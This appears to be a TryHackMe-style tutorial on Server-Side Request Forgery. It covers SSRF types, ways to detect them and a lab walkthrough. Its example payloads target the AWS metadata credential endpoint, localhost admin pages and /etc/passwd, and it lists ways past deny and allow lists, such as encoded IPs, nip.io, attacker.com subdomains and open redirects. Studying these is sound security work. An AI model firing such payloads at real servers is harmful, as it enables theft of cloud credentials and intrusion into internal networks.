# **1. Server-Side Request Forgery (SSRF)**

## **📌 1.1 Room Overview**

In this section, you'll learn:  
✔ **What an SSRF attack is**  
✔ **The impact of SSRF vulnerabilities**  
✔ **Different types of SSRF attacks**  
✔ **How to discover and exploit SSRF**  
✔ **Bypassing SSRF protections**

---

## **📌 1.2 What is SSRF?**

**SSRF (Server-Side Request Forgery)** is a web security vulnerability that allows an attacker to **manipulate a server into making unintended HTTP requests** to internal or external resources.

🔹 **How it works:**

- The attacker **controls a request parameter** that the web application uses to fetch a remote resource.
- Instead of fetching a legitimate resource, the attacker **redirects the request** to an **unauthorized internal service**.
- The **server processes the request** and may **return sensitive data** or **interact with internal services**.

📌 **Example SSRF attack URL:**

```
http://vulnerable-app.com/fetch?url=http://169.254.169.254/latest/meta-data/
```

✔ The above request **tricks the server** into accessing AWS metadata and exposing credentials.

---

## **📌 1.3 Types of SSRF**

### **🔹 1. Regular SSRF**

✔ The **server response is visible** to the attacker.  
✔ Attackers can use this to **retrieve sensitive information** from internal services.

📌 **Example (SSRF to extract private IPs)**

```
http://vulnerable.com/fetch?url=http://localhost/admin
```

✔ If the response reveals admin panel contents, the attacker gains **unauthorized access**.

---

### **🔹 2. Blind SSRF**

✔ The attacker **cannot see** the server’s response.  
✔ Exploited via **side effects** like logging requests, triggering actions, or exfiltrating data.

📌 **Example (SSRF triggering an internal request)**

```
http://vulnerable.com/fetch?url=http://internal-api/data
```

✔ No visible response, but logs may show the internal API was accessed.

---

## **📌 1.4 Impact of SSRF Attacks**

🚨 **A successful SSRF attack can result in:**

🔴 **Unauthorized Access** – Attackers access internal admin panels, databases, or cloud services.  
🔴 **Data Leakage** – Extract sensitive data such as AWS metadata, authentication tokens, or internal IPs.  
🔴 **Network Pivoting** – Use the vulnerable server as a foothold to attack internal networks.  
🔴 **Remote Code Execution (RCE)** – Exploiting SSRF with other vulnerabilities can lead to **full system compromise**.

📌 **Example SSRF attack leaking AWS credentials:**

```
http://vulnerable.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

✔ Extracts AWS **access keys**, allowing **full control** over cloud services.

---

🚀 **Next, we’ll cover how to find and exploit SSRF vulnerabilities!**

---
# **2. Identifying SSRF Vulnerabilities**

## **📌 2.1 Common Indicators of SSRF**

SSRF vulnerabilities are typically found in **web applications that fetch external resources**. These requests are **controlled via user input**, which an attacker can **manipulate** to make arbitrary requests.

### **🔎 2.1.1 Common SSRF Injection Points**

✔ **Partial URLs (hostname only)**

```
http://vulnerable.com/fetch?url=example.com
```

🔹 The app **appends `http://` automatically**, allowing injection of internal IPs.  
📌 **Malicious payload:**

```
http://vulnerable.com/fetch?url=169.254.169.254
```

✔ **Only the path is provided**

```
http://vulnerable.com/fetch?path=/image.jpg
```

🔹 If the server **automatically appends `https://example.com`**, we can inject **arbitrary paths**.  
📌 **Malicious payload:**

```
http://vulnerable.com/fetch?path=../../../../etc/passwd
```

✔ **User-controlled API endpoints**

```
http://vulnerable.com/proxy?api=api.weather.com
```

📌 **Malicious payload to query internal services:**

```
http://vulnerable.com/proxy?api=http://localhost:22
```

✔ **User-controlled URL parameters**

```
http://vulnerable.com/redirect?next=https://example.com
```

📌 **Redirect to internal services:**

```
http://vulnerable.com/redirect?next=http://127.0.0.1/admin
```

---

## **📌 2.2 Detecting Blind SSRF**

In some cases, **the server does not return the response** directly to the attacker (**Blind SSRF**). In such cases, **external monitoring tools** are required to detect if a request was made.

### **🔹 2.2.1 Tools to Monitor Blind SSRF**

✔ **RequestBin (requestbin.com)** – Captures HTTP requests made by the vulnerable server.  
✔ **Burp Collaborator** – Monitors DNS and HTTP requests made during an SSRF attempt.  
✔ **Your own HTTP server** – Set up a server to receive requests:

```
python3 -m http.server 8080
```

📌 **Payload to detect Blind SSRF:**

```
http://vulnerable.com/fetch?url=http://YOUR-HTTP-SERVER.com
```

✔ If your server **logs a request**, the app is vulnerable to SSRF.

---
# **3. Bypassing SSRF Protections**

## **📌 3.1 Security Checks Against SSRF**

Security-aware developers may implement **rules** to restrict SSRF attacks. These typically involve **Deny Lists** and **Allow Lists**.

### **🔹 3.1.1 Deny Lists (Block Specific Resources)**

A **Deny List** blocks access to certain IPs, domains, or patterns but **allows everything else**.

#### **Common Deny List Entries**

- **Localhost references** (to prevent querying internal services)
    
    ```
    127.0.0.1, localhost, 0.0.0.0
    ```
    
- **Cloud metadata service** (to prevent exposure of cloud credentials)
    
    ```
    169.254.169.254
    ```
    

#### **🛠️ Bypassing Deny Lists**

Developers often forget that **IP addresses have multiple valid representations**. Attackers can use:  
✔ **Alternative Localhost Representations**

```
127.1, 127.0.1, 127.0.0.2, 2130706433 (Decimal), 017700000001 (Octal)
```

✔ **Wildcard Bypass**

```
127.*.*.*
```

✔ **DNS-based Bypass**

```
127.0.0.1.nip.io (resolves to localhost)
```

✔ **Cloud Metadata Bypass**

```
Register a subdomain pointing to 169.254.169.254
```

---

### **🔹 3.1.2 Allow Lists (Restrict to Specific Domains)**

An **Allow List** denies everything except **pre-approved domains**.  
📌 **Example:**

```
URL must start with https://website.thm
```

#### **🛠️ Bypassing Allow Lists**

✔ **Using Subdomains**  
If `website.thm` is allowed, an attacker can create:

```
https://website.thm.attacker.com
```

✔ **Using URL Encoding Tricks**  
If the app **only checks the prefix**, encode a payload:

```
https://website.thm@attacker.com
```

✔ **Using Open Redirects**  
If `website.thm/link?url=...` redirects, use it for SSRF:

```
https://website.thm/link?url=http://attacker.com
```

✔ **Using Malformed URLs**

```
https://website.thm%20attacker.com
https://website.thm%2F%2F.attacker.com
```

---

## **📌 3.2 Using Open Redirects for SSRF**

Some websites **log clicks** by first sending users through an internal redirect system.  
📌 **Example Redirect URL:**

```
https://website.thm/link?url=https://tryhackme.com
```

🚀 **SSRF Bypass Using Open Redirect:**

```
https://website.thm/link?url=http://internal-system
```

---

### **🔎 Key Takeaways**

✔ **Deny Lists are bypassed with alternative IP encodings.**  
✔ **Allow Lists are bypassed with subdomains, encoding, or redirects.**  
✔ **Open Redirects can be weaponized for SSRF attacks.**

🚀 **Next, we will explore advanced SSRF exploitation techniques!**

---
# **4. SSRF Exploitation - Practical Scenario**

## **📌 4.1 Scenario Overview**

We discovered two endpoints:

1. **`/private`** - Blocked due to IP restrictions.
2. **`/customers/new-account-page`** - Allows avatar selection.

### **Objective**

🛠️ **Exploit the avatar upload functionality to retrieve contents from the `/private` endpoint** bypassing the restriction.

---

## **📌 4.2 Steps to Exploit SSRF in Avatar Upload**

### **🔹 Step 1: Create an Account and Log In**

- Go to **[Acme IT Support Website](https://10-10-235-41.p.thmlabs.com/)**
- **Sign up and log in** to access the customer dashboard.
- Navigate to **`/customers/new-account-page`** to view the avatar selection feature.

---

### **🔹 Step 2: Inspect the Avatar Selection Form**

- **Right-click** on the avatar selection form and select **View Page Source** or **Inspect Element**.
- Locate the **avatar input field** that stores the image path.
- The avatar uses **base64 encoding**, confirming the image is processed as raw data.

---

### **🔹 Step 3: Attempt SSRF to Fetch `/private` Data**

- **Modify the avatar value** in the form to `private` to check if the server accesses it:
    
    ```
    private
    ```
    
- **Submit the form** and observe the error message:
    
    ```
    Error: The path cannot start with /private
    ```
    

---

### **🔹 Step 4: Bypass the IP Restriction with Path Traversal**

- Modify the avatar field **using directory traversal**:
    
    ```
    x/../private
    ```
    
- **Submit the form again**, and the request bypasses the restriction!

---

### **🔹 Step 5: Extract the Flag**

- **View the page source** again after updating the avatar.
- Locate the **base64-encoded image data** inside the avatar field.
- **Decode the base64 content** using:
    
    ```
    echo "BASE64_ENCODED_STRING" | base64 -d
    ```
    
- The **decoded content reveals the flag**!

---

## **📌 4.3 Key Takeaways**

✔ **Deny List Protections can be bypassed using directory traversal.**  
✔ **SSRF can be used to retrieve restricted files via indirect web requests.**  
✔ **Base64 encoding can be leveraged to extract data from an SSRF exploit.**

🚀 **Next, we will explore more advanced SSRF bypass techniques!**